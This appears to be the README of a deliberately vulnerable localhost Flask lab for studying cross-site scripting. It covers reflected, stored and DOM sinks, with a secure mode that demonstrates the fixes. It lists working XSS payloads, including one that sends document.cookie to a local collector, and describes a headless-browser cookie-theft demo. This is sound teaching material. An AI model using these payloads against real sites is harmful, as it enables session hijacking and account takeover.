# XSS Lab

A deliberately vulnerable Flask app for studying **Cross-Site Scripting** on
your own machine, alongside your RCE / SQLi / BOLA labs. Everything binds to
`127.0.0.1` only — do not expose it to a network.

## Covers

| Class        | Endpoint              | Sink                                  |
|--------------|-----------------------|---------------------------------------|
| Reflected    | `/search?q=`          | user input echoed into the HTML       |
| Stored       | `/guestbook`          | saved comment rendered to all viewers |
| DOM-based    | `/welcome#name=`      | `innerHTML` in `static/welcome.js`    |

A `SECURE_MODE=1` switch flips every sink to its patched form so you can study
the fix side by side: HTML output encoding, `HttpOnly` cookie, and a strict
`Content-Security-Policy`.

## Files

- `app.py` — the target app (vulnerable by default, patched with `SECURE_MODE=1`)
- `attacker_server.py` — localhost collector that logs any data an injection exfiltrates
- `test_xss.py` — text-only harness: starts the app and reports VULNERABLE/BLOCKED per sink
- `exploit_live.js` — headless-browser demo that actually runs the payload and steals the cookie

## Setup

```bash
pip install flask requests          # test harness
# Node + Playwright + Chromium are already available for the live demo
```

## Quick study (text only, no browser)

```bash
python test_xss.py
```

Starts the app in both modes and prints, for each sink, whether the marker
payload landed as live markup or as inert encoded text:

```
=== default (vulnerable) ===
  [VULNERABLE] Reflected  /search?q=
  [VULNERABLE] Stored     /guestbook
  [VULNERABLE] DOM sink   /welcome (innerHTML)
  cookie HttpOnly: False   CSP header: False

=== SECURE_MODE=1 (patched) ===
  [BLOCKED   ] Reflected  /search?q=
  [BLOCKED   ] Stored     /guestbook
  [BLOCKED   ] DOM sink   /welcome (innerHTML)
  cookie HttpOnly: True   CSP header: True
```

## Live exploit (real cookie theft)

Three terminals:

```bash
python app.py                 # 1) victim app   -> :5000
python attacker_server.py     # 2) collector    -> :9000
node exploit_live.js          # 3) run the attack
```

Vulnerable mode — the collector logs the victim's session cookie:

```
[2026-...] received: session=alice-SECRET-TOKEN-1337
```

Now stop `app.py`, restart it with `SECURE_MODE=1`, and rerun step 3. The same
payload is neutralised — `loot.txt` stays empty.

## Try by hand in a browser

With `python app.py` running, open `http://127.0.0.1:5000` and try:

- Reflected: `http://127.0.0.1:5000/search?q=<script>alert(1)</script>`
- Stored: post `<script>alert(document.cookie)</script>` to the guestbook
- DOM: `http://127.0.0.1:5000/welcome#name=<img src=x onerror=alert(1)>`

## Payloads worth studying

```html
<script>alert(1)</script>                              <!-- basic -->
<img src=x onerror=alert(document.cookie)>             <!-- no <script> needed -->
<svg onload=alert(1)>                                  <!-- SVG event handler -->
"><script>alert(1)</script>                            <!-- breaks out of an attribute -->
<img src=x onerror="new Image().src='http://127.0.0.1:9000/log?c='+document.cookie">
```

## The three defenses (all in `SECURE_MODE`)

1. **Output encoding** — render user data as text, not markup (`html.escape`).
2. **Safe DOM APIs** — `textContent` instead of `innerHTML` for the client sink.
3. **Defense in depth** — `HttpOnly` cookies (JS can't read the session) and a
   `Content-Security-Policy` that refuses inline/event-handler scripts.
